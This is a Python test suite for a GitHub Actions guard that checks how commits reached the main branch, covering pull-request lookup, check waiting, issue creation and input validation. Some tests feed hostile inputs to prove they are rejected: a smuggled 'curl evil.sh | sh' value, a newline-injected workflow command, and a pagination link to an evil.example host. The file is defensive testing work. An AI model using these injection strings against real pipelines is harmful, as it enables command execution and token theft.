"""Behavioural tests for main-guard: how each pushed commit reached the guarded branch.

Run from the repo root:  python3 -m unittest discover -s tests -v
"""

from __future__ import annotations

import contextlib
import importlib.util
import io
import json
import os
import sys
import tempfile
import unittest
import urllib.error
from pathlib import Path
from unittest import mock

SCRIPT_PATH = Path(__file__).resolve().parents[1] / ".github/actions/main-guard/guard.py"
_spec = importlib.util.spec_from_file_location("guard", SCRIPT_PATH)
guard = importlib.util.module_from_spec(_spec)
sys.modules["guard"] = guard
_spec.loader.exec_module(guard)

REPO = "cgf-dsi/batio-api"
BEFORE = "b" * 40
FIRST = "c" * 40
AFTER = "d" * 40  # the head of the push
PR_HEAD = "e" * 40  # the pull request's head commit, where its validation ran
ZERO = "0" * 40


def merged_pull(number: int = 7, base: str = "main", head_sha: str = PR_HEAD) -> dict:
    return {
        "number": number,
        "html_url": f"https://github.com/{REPO}/pull/{number}",
        "state": "closed",
        "merged_at": "2026-12-14T10:00:00Z",
        "base": {"ref": base},
        "head": {"sha": head_sha},
    }


def unmerged_pull(state: str) -> dict:
    pull = merged_pull()
    pull.update(state=state, merged_at=None)
    return pull


def check_run(name: str = "validate", conclusion: str | None = "success", status: str = "completed") -> dict:
    return {
        "name": name,
        "status": status,
        "conclusion": conclusion,
        "head_sha": PR_HEAD,
        "html_url": f"https://github.com/{REPO}/runs/1",
    }


def own_run(name: str = "guard / Check how commits reached main") -> dict:
    """A check run of this guard's own workflow run (GITHUB_RUN_ID 4242), still running."""
    run = check_run(name, conclusion=None, status="in_progress")
    run["details_url"] = f"https://github.com/{REPO}/actions/runs/4242/job/99"
    run["html_url"] = f"https://github.com/{REPO}/actions/runs/4242/job/99"
    return run


def compare(status: str, *shas: str) -> dict:
    return {"status": status, "commits": [{"sha": sha} for sha in shas]}


def runs_page(*runs: dict) -> dict:
    return {"total_count": len(runs), "check_runs": list(runs)}


class Answers:
    """Successive answers to the same request; the last one repeats."""

    def __init__(self, *answers: object) -> None:
        self.answers = list(answers)

    def next(self) -> object:
        return self.answers.pop(0) if len(self.answers) > 1 else self.answers[0]


class FakeClock:
    """Stands in for time.monotonic and time.sleep: sleeping moves the clock, instantly."""

    def __init__(self) -> None:
        self.now = 1000.0
        self.sleeps: list[float] = []

    def monotonic(self) -> float:
        return self.now

    def sleep(self, seconds: float) -> None:
        self.sleeps.append(seconds)
        self.now += seconds


class FakeGitHub:
    """Serves canned API responses by method and path (query string ignored)."""

    def __init__(self, routes: dict[str, object]) -> None:
        self.routes = routes
        self.calls: list[tuple[str, str, object]] = []

    def _answer(self, method: str, path: str, body: object = None) -> object:
        self.calls.append((method, path, body))
        key = f"{method} {path.split('?')[0]}"
        if key not in self.routes:
            raise AssertionError(f"unexpected API call: {key}")
        answer = self.routes[key]
        if isinstance(answer, Answers):
            answer = answer.next()
        if isinstance(answer, Exception):
            raise answer
        return answer

    def get(self, path: str) -> object:
        return self._answer("GET", path)

    def count(self, method: str, path: str) -> int:
        return self.paths(method).count(path)

    def get_pages(self, path: str) -> list[object]:
        return [self._answer("GET", path)]

    def get_list(self, path: str) -> list[object]:
        return list(self._answer("GET", path))

    def post(self, path: str, body: dict) -> object:
        return self._answer("POST", path, body)

    def paths(self, method: str) -> list[str]:
        return [path.split("?")[0] for verb, path, _ in self.calls if verb == method]

    def posted(self, path: str) -> list[object]:
        return [body for verb, called, body in self.calls if verb == "POST" and called.split("?")[0] == path]


def not_found() -> Exception:
    return guard.ApiError(404, "GET", "https://api.github.com/x", "Not Found")


def created_issue(number: int = 41, labels: tuple[str, ...] = ("main-guard",)) -> dict:
    return {
        "number": number,
        "html_url": f"https://github.com/{REPO}/issues/{number}",
        "labels": [{"name": label} for label in labels],
    }


class GuardResult:
    def __init__(self, exit_code: int, stdout: str, summary: str, api: FakeGitHub, clock: FakeClock) -> None:
        self.exit_code = exit_code
        self.stdout = stdout
        self.summary = summary
        self.api = api
        self.clock = clock

    def workflow_commands(self) -> list[str]:
        return [line for line in self.stdout.splitlines() if line.startswith("::")]


class ClassifyCommitTest(unittest.TestCase):
    def test_commit_from_a_merged_pull_request_whose_checks_passed_is_ok(self) -> None:
        verdict = guard.classify_commit(AFTER, [merged_pull()], [check_run("validate"), check_run("lint")])

        self.assertEqual(guard.Verdict.OK, verdict)

    def test_commit_without_a_merged_pull_request_is_flagged(self) -> None:
        cases = {
            "no pull request": [],
            "an open pull request": [unmerged_pull("open")],
            "a pull request closed without merging": [unmerged_pull("closed")],
        }
        for name, pulls in cases.items():
            with self.subTest(name):
                self.assertEqual(guard.Verdict.NO_MERGED_PULL, guard.classify_commit(AFTER, pulls, []))

    def test_merged_pull_request_with_a_failed_or_cancelled_check_is_flagged(self) -> None:
        for conclusion in ("failure", "cancelled", "timed_out", "action_required", "stale"):
            with self.subTest(conclusion):
                runs = [check_run("lint"), check_run("validate", conclusion)]

                verdict = guard.classify_commit(AFTER, [merged_pull()], runs)

                self.assertEqual(guard.Verdict.FAILED_CHECKS, verdict)

    def test_merged_pull_request_without_any_check_is_ok(self) -> None:
        # Only files the path filters ignore changed, so no workflow ran.
        self.assertEqual(guard.Verdict.OK, guard.classify_commit(AFTER, [merged_pull()], []))

    def test_neutral_and_skipped_checks_pass(self) -> None:
        runs = [check_run("docs", "neutral"), check_run("deploy-preview", "skipped")]

        self.assertEqual(guard.Verdict.OK, guard.classify_commit(AFTER, [merged_pull()], runs))

    def test_a_check_still_running_is_flagged_as_pending(self) -> None:
        # main() waits for the checks first; what is still running at its deadline is flagged.
        for status in ("queued", "in_progress", "waiting", "requested", "pending"):
            with self.subTest(status):
                runs = [check_run("validate"), check_run("slow", conclusion=None, status=status)]

                verdict = guard.classify_commit(AFTER, [merged_pull()], runs)

                self.assertEqual(guard.Verdict.PENDING_CHECKS, verdict)

    def test_a_failed_check_outranks_a_pending_one(self) -> None:
        runs = [check_run("validate", "failure"), check_run("slow", conclusion=None, status="in_progress")]

        self.assertEqual(guard.Verdict.FAILED_CHECKS, guard.classify_commit(AFTER, [merged_pull()], runs))


class MainTest(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)

    def run_guard(
        self,
        routes: dict[str, object],
        *,
        event_name: str = "push",
        event: dict | None = None,
        sha: str = "",
    ) -> GuardResult:
        event_file = self.tmp / "event.json"
        event_file.write_text(json.dumps(event if event is not None else {"before": BEFORE, "after": AFTER}))
        summary_file = self.tmp / "summary.md"
        env = {
            "GH_TOKEN": "ghs_test",
            "SHA": sha,
            "GITHUB_REPOSITORY": REPO,
            "GITHUB_REF": "refs/heads/main",
            "GITHUB_EVENT_NAME": event_name,
            "GITHUB_EVENT_PATH": str(event_file),
            "GITHUB_SERVER_URL": "https://github.com",
            "GITHUB_API_URL": "https://api.github.com",
            "GITHUB_RUN_ID": "4242",
            "GITHUB_ACTOR": "fofanaabou",
            "GITHUB_STEP_SUMMARY": str(summary_file),
        }
        api = FakeGitHub(routes)
        clock = FakeClock()
        stdout = io.StringIO()
        with mock.patch.dict(os.environ, env, clear=True), \
                mock.patch.object(guard, "GitHub", return_value=api), \
                mock.patch.object(guard.time, "monotonic", clock.monotonic), \
                mock.patch.object(guard.time, "sleep", clock.sleep), \
                contextlib.redirect_stdout(stdout):
            exit_code = guard.main()
        summary = summary_file.read_text(encoding="utf-8") if summary_file.exists() else ""
        return GuardResult(exit_code, stdout.getvalue(), summary, api, clock)

    @staticmethod
    def routes() -> dict[str, object]:
        """A push of FIRST then AFTER, both from pull request #7 whose checks passed."""
        return {
            f"GET repos/{REPO}/compare/{BEFORE}...{AFTER}": compare("ahead", FIRST, AFTER),
            f"GET repos/{REPO}/commits/{FIRST}/pulls": [merged_pull()],
            f"GET repos/{REPO}/commits/{AFTER}/pulls": [merged_pull()],
            f"GET repos/{REPO}/commits/{PR_HEAD}/check-runs": runs_page(check_run()),
            f"GET repos/{REPO}/issues": [],
            f"GET repos/{REPO}/labels/main-guard": {"name": "main-guard"},
            f"POST repos/{REPO}/issues": created_issue(),
        }

    # -- a push through merged, green pull requests -----------------------------

    def test_push_of_merged_pull_request_commits_passes_and_opens_no_issue(self) -> None:
        result = self.run_guard(self.routes())

        self.assertEqual(0, result.exit_code)
        self.assertEqual([], result.api.paths("POST"))
        self.assertIn(FIRST[:12], result.summary)
        self.assertIn(AFTER[:12], result.summary)
        self.assertNotIn("::error", result.stdout)

    def test_checks_are_read_from_the_pull_request_head_not_the_pushed_commit(self) -> None:
        result = self.run_guard(self.routes())

        reads = result.api.paths("GET")
        self.assertIn(f"repos/{REPO}/commits/{PR_HEAD}/check-runs", reads)
        self.assertNotIn(f"repos/{REPO}/commits/{AFTER}/check-runs", reads)

    # -- flagged commits --------------------------------------------------------

    def test_direct_push_opens_a_labelled_issue_and_fails(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = []

        result = self.run_guard(routes)

        self.assertEqual(1, result.exit_code)
        [issue] = result.api.posted(f"repos/{REPO}/issues")
        self.assertEqual(["main-guard"], issue["labels"])
        self.assertIn(AFTER, issue["title"])
        self.assertIn("without a merged pull request", issue["title"])
        self.assertIn("::error title=Unguarded commit::", result.stdout)
        self.assertIn("NO_MERGED_PULL", result.summary)

    def test_failed_checks_issue_names_the_pull_request_and_the_failed_check(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{PR_HEAD}/check-runs"] = runs_page(
            check_run("lint"), check_run("validate", "failure")
        )

        result = self.run_guard(routes)

        self.assertEqual(1, result.exit_code)
        issues = result.api.posted(f"repos/{REPO}/issues")
        self.assertEqual(2, len(issues))  # FIRST and AFTER both came through pull request #7
        self.assertIn("checks failed", issues[0]["title"])
        self.assertIn(f"https://github.com/{REPO}/pull/7", issues[0]["body"])
        self.assertIn("`validate` (failure)", issues[0]["body"])
        self.assertNotIn("lint", issues[0]["body"])

    def test_every_commit_of_the_push_is_classified(self) -> None:
        middle = "f" * 40
        routes = self.routes()
        routes[f"GET repos/{REPO}/compare/{BEFORE}...{AFTER}"] = compare("ahead", FIRST, middle, AFTER)
        routes[f"GET repos/{REPO}/commits/{middle}/pulls"] = []

        result = self.run_guard(routes)

        [issue] = result.api.posted(f"repos/{REPO}/issues")
        self.assertIn(middle, issue["title"])
        for sha in (FIRST, middle, AFTER):
            self.assertIn(f"repos/{REPO}/commits/{sha}/pulls", result.api.paths("GET"))

    def test_pull_request_merged_into_another_branch_does_not_count(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = [merged_pull(base="develop")]

        result = self.run_guard(routes)

        [issue] = result.api.posted(f"repos/{REPO}/issues")
        self.assertIn(AFTER, issue["title"])
        self.assertIn("without a merged pull request", issue["title"])

    # -- idempotence and the label ----------------------------------------------

    def test_commit_with_an_open_main_guard_issue_gets_no_duplicate(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = []
        routes[f"GET repos/{REPO}/issues"] = [
            {
                "number": 12,
                "html_url": f"https://github.com/{REPO}/issues/12",
                "title": f"main-guard: {AFTER} reached main without a merged pull request",
            }
        ]

        result = self.run_guard(routes)

        self.assertEqual([], result.api.posted(f"repos/{REPO}/issues"))
        self.assertEqual(1, result.exit_code)  # still flagged, still red
        self.assertIn("#12", result.summary)

    def test_issues_are_looked_up_by_the_main_guard_label_and_open_state(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = []

        result = self.run_guard(routes)

        [lookup] = [path for verb, path, _ in result.api.calls if path.startswith(f"repos/{REPO}/issues?")]
        self.assertIn("state=open", lookup)
        self.assertIn("labels=main-guard", lookup)

    def test_missing_label_is_created_before_the_issue(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = []
        routes[f"GET repos/{REPO}/labels/main-guard"] = not_found()
        routes[f"POST repos/{REPO}/labels"] = {"name": "main-guard"}

        result = self.run_guard(routes)

        self.assertEqual(
            [f"repos/{REPO}/labels", f"repos/{REPO}/issues"], result.api.paths("POST")
        )
        [label] = result.api.posted(f"repos/{REPO}/labels")
        self.assertEqual("main-guard", label["name"])

    def test_issue_opened_without_the_label_fails_loudly(self) -> None:
        # GitHub silently drops labels the token may not set.
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = []
        routes[f"POST repos/{REPO}/issues"] = created_issue(labels=())

        result = self.run_guard(routes)

        self.assertEqual(1, result.exit_code)
        self.assertIn("::error title=main-guard could not check::", result.stdout)
        self.assertIn("without the main-guard label", result.stdout)

    # -- checks still running ----------------------------------------------------

    def test_a_running_check_is_waited_for_then_judged(self) -> None:
        cases = {"it then fails": ("failure", 1), "it then passes": ("success", 0)}
        for name, (conclusion, exit_code) in cases.items():
            with self.subTest(name):
                routes = self.routes()
                routes[f"GET repos/{REPO}/commits/{PR_HEAD}/check-runs"] = Answers(
                    runs_page(check_run("validate", conclusion=None, status="in_progress")),
                    runs_page(check_run("validate", conclusion)),
                )

                result = self.run_guard(routes)

                self.assertEqual(exit_code, result.exit_code)
                self.assertTrue(result.clock.sleeps)
                self.assertEqual(2, result.api.count("GET", f"repos/{REPO}/commits/{PR_HEAD}/check-runs"))

    def test_a_check_still_running_at_the_deadline_is_flagged(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/compare/{BEFORE}...{AFTER}"] = compare("ahead", AFTER)
        routes[f"GET repos/{REPO}/commits/{PR_HEAD}/check-runs"] = runs_page(
            check_run("lint"), check_run("validate", conclusion=None, status="in_progress")
        )

        result = self.run_guard(routes)

        self.assertEqual(1, result.exit_code)
        self.assertLessEqual(sum(result.clock.sleeps), guard.CHECKS_WAIT_SECONDS)
        self.assertGreaterEqual(sum(result.clock.sleeps), guard.CHECKS_WAIT_SECONDS - guard.CHECKS_POLL_SECONDS)
        [issue] = result.api.posted(f"repos/{REPO}/issues")
        self.assertIn("checks were still running", issue["title"])
        self.assertIn("`validate` (in_progress)", issue["body"])
        self.assertIn("PENDING_CHECKS", result.summary)

    def test_the_guards_own_run_is_not_waited_for(self) -> None:
        # The pull request's head is the pushed commit, where this guard itself is running.
        routes = self.routes()
        routes[f"GET repos/{REPO}/compare/{BEFORE}...{AFTER}"] = compare("ahead", AFTER)
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = [merged_pull(head_sha=AFTER)]
        routes[f"GET repos/{REPO}/commits/{AFTER}/check-runs"] = runs_page(check_run("validate"), own_run())

        result = self.run_guard(routes)

        self.assertEqual(0, result.exit_code)
        self.assertEqual([], result.clock.sleeps)

    # -- the pull request lookup ---------------------------------------------------

    def test_pull_request_lookup_is_retried_once_before_flagging(self) -> None:
        # GitHub can take a moment to associate a just-merged pull request with its commits.
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = Answers([], [merged_pull()])

        result = self.run_guard(routes)

        self.assertEqual(0, result.exit_code)
        self.assertEqual(2, result.api.count("GET", f"repos/{REPO}/commits/{AFTER}/pulls"))
        self.assertTrue(result.clock.sleeps)

    def test_commit_still_without_a_pull_request_after_the_retry_is_flagged(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = []

        result = self.run_guard(routes)

        self.assertEqual(1, result.exit_code)
        self.assertEqual(2, result.api.count("GET", f"repos/{REPO}/commits/{AFTER}/pulls"))

    # -- untrusted text ------------------------------------------------------------

    def test_untrusted_names_in_the_issue_are_code_and_mention_no_one(self) -> None:
        routes = self.routes()
        pull = merged_pull()
        pull["title"] = "Fix it @cgf-dsi/everyone **now**\n# Heading"
        routes[f"GET repos/{REPO}/commits/{FIRST}/pulls"] = [pull]
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = [pull]
        routes[f"GET repos/{REPO}/commits/{PR_HEAD}/check-runs"] = runs_page(
            check_run("evil `@someone`\n[link](https://evil.example) #1", "failure")
        )

        result = self.run_guard(routes)

        body = result.api.posted(f"repos/{REPO}/issues")[0]["body"]
        self.assertIn("`Fix it @cgf-dsi/everyone **now** # Heading`", body)
        self.assertIn("`evil '@someone' [link](https://evil.example) #1` (failure)", body)
        for line in body.splitlines():
            self.assertFalse(line.startswith("#"), line)
            self.assertFalse(line.startswith("["), line)
        outside_code = "".join(body.split("`")[0::2])
        self.assertNotIn("@", outside_code)

    def test_newlines_in_the_sha_input_cannot_start_a_workflow_command(self) -> None:
        result = self.run_guard(
            self.routes(), event_name="workflow_dispatch", event={}, sha=f"{FIRST}\n::warning::injected"
        )

        self.assertEqual(1, result.exit_code)
        [command] = result.workflow_commands()
        self.assertTrue(command.startswith("::error title=main-guard could not check::"), command)
        self.assertNotIn("\n::warning", result.summary)

    # -- the push range ----------------------------------------------------------

    def test_force_push_classifies_every_new_commit(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/compare/{BEFORE}...{AFTER}"] = compare("diverged", FIRST, AFTER)
        routes[f"GET repos/{REPO}/commits/{FIRST}/pulls"] = []

        result = self.run_guard(routes)

        self.assertEqual(1, result.exit_code)
        self.assertIn(f"repos/{REPO}/commits/{FIRST}/pulls", result.api.paths("GET"))
        self.assertIn(f"repos/{REPO}/commits/{AFTER}/pulls", result.api.paths("GET"))
        [issue] = result.api.posted(f"repos/{REPO}/issues")
        self.assertIn(FIRST, issue["title"])
        self.assertIn("::warning title=Not a fast-forward::", result.stdout)
        self.assertIn("diverged", result.summary)

    def test_force_push_opens_one_issue_per_new_commit_and_none_twice(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/compare/{BEFORE}...{AFTER}"] = compare("diverged", FIRST, AFTER)
        routes[f"GET repos/{REPO}/commits/{FIRST}/pulls"] = []
        routes[f"GET repos/{REPO}/commits/{AFTER}/pulls"] = []
        routes[f"GET repos/{REPO}/issues"] = [
            {"number": 12, "title": f"main-guard: {FIRST} reached main without a merged pull request"}
        ]

        result = self.run_guard(routes)

        [issue] = result.api.posted(f"repos/{REPO}/issues")
        self.assertIn(AFTER, issue["title"])
        self.assertIn("#12 (already open)", result.summary)

    def test_unknown_before_commit_fails_the_job(self) -> None:
        # Falling back to the head would leave the rest of the push unchecked, silently.
        routes = self.routes()
        routes[f"GET repos/{REPO}/compare/{BEFORE}...{AFTER}"] = not_found()

        result = self.run_guard(routes)

        self.assertEqual(1, result.exit_code)
        self.assertFalse(any(path.endswith("/pulls") for path in result.api.paths("GET")))
        self.assertIn("::error title=main-guard could not check::", result.stdout)
        self.assertIn(BEFORE, result.summary)

    def test_push_that_deletes_the_branch_passes_without_checking(self) -> None:
        events = {
            "deleted flag": {"before": BEFORE, "after": ZERO, "deleted": True},
            "zero head": {"before": BEFORE, "after": ZERO},
        }
        for name, event in events.items():
            with self.subTest(name):
                result = self.run_guard(self.routes(), event=event)

                self.assertEqual(0, result.exit_code)
                self.assertEqual([], result.api.calls)
                self.assertIn("deleted", result.summary)

    def test_push_that_creates_the_branch_classifies_its_head(self) -> None:
        result = self.run_guard(self.routes(), event={"before": ZERO, "after": AFTER})

        self.assertEqual(0, result.exit_code)
        self.assertFalse(any("/compare/" in path for path in result.api.paths("GET")))
        self.assertIn(f"repos/{REPO}/commits/{AFTER}/pulls", result.api.paths("GET"))

    # -- manual runs and bad input --------------------------------------------------

    def test_manual_run_checks_the_given_commit_only(self) -> None:
        result = self.run_guard(self.routes(), event_name="workflow_dispatch", event={}, sha=FIRST)

        self.assertEqual(0, result.exit_code)
        self.assertFalse(any("/compare/" in path for path in result.api.paths("GET")))
        self.assertEqual(
            [f"repos/{REPO}/commits/{FIRST}/pulls"],
            [path for path in result.api.paths("GET") if path.endswith("/pulls")],
        )

    def test_manual_run_rejects_anything_but_a_full_commit_sha(self) -> None:
        for bad in ("abc1234", "main", FIRST.upper(), FIRST + "0", "'; curl evil.sh | sh #"):
            with self.subTest(bad=bad):
                result = self.run_guard(self.routes(), event_name="workflow_dispatch", event={}, sha=bad)

                self.assertEqual(1, result.exit_code)
                self.assertIn("not a full commit SHA", result.stdout)
                self.assertEqual([], result.api.calls)

    def test_run_that_is_neither_a_push_nor_given_a_sha_fails(self) -> None:
        result = self.run_guard(self.routes(), event_name="schedule", event={})

        self.assertEqual(1, result.exit_code)
        self.assertIn("schedule", result.stdout)
        self.assertEqual([], result.api.calls)

    def test_api_failure_fails_the_job_and_names_the_cause(self) -> None:
        routes = self.routes()
        routes[f"GET repos/{REPO}/commits/{FIRST}/pulls"] = guard.ApiError(
            403, "GET", f"https://api.github.com/repos/{REPO}/commits/{FIRST}/pulls",
            "Resource not accessible by integration",
        )

        result = self.run_guard(routes)

        self.assertEqual(1, result.exit_code)
        self.assertIn("HTTP 403", result.stdout)
        self.assertIn("Resource not accessible by integration", result.summary)


class FakeResponse:
    def __init__(self, body: object, link: str = "") -> None:
        self._raw = json.dumps(body).encode() if body is not None else b""
        self.headers = {"Link": link} if link else {}

    def read(self) -> bytes:
        return self._raw

    def __enter__(self) -> "FakeResponse":
        return self

    def __exit__(self, *exc: object) -> None:
        return None


class GitHubClientTest(unittest.TestCase):
    def test_get_list_follows_the_next_link_and_sends_the_token(self) -> None:
        next_url = "https://api.github.com/repos/o/r/issues?page=2"
        pages = iter([FakeResponse([1, 2], f'<{next_url}>; rel="next", <{next_url}>; rel="last"'), FakeResponse([3])])
        requests = []

        def urlopen(request, timeout):
            requests.append(request)
            return next(pages)

        with mock.patch.object(guard.urllib.request, "urlopen", urlopen):
            items = guard.GitHub("ghs_test", "https://api.github.com").get_list("repos/o/r/issues")

        self.assertEqual([1, 2, 3], items)
        self.assertEqual(next_url, requests[1].full_url)
        self.assertEqual("Bearer ghs_test", requests[0].get_header("Authorization"))

    def test_next_link_outside_the_api_is_refused(self) -> None:
        response = FakeResponse([1], '<https://evil.example/steal>; rel="next"')

        with mock.patch.object(guard.urllib.request, "urlopen", return_value=response), \
                self.assertRaises(guard.ApiError):
            guard.GitHub("ghs_test", "https://api.github.com").get_list("repos/o/r/issues")

    def test_http_error_becomes_an_api_error_with_status_and_message(self) -> None:
        error = urllib.error.HTTPError(
            "https://api.github.com/repos/o/r/labels/x", 404, "Not Found", {},
            io.BytesIO(b'{"message": "Not Found"}'),
        )

        with mock.patch.object(guard.urllib.request, "urlopen", side_effect=error), \
                self.assertRaises(guard.ApiError) as caught:
            guard.GitHub("ghs_test", "https://api.github.com").get("repos/o/r/labels/x")

        self.assertEqual(404, caught.exception.status)
        self.assertIn("Not Found", str(caught.exception))


if __name__ == "__main__":
    unittest.main()
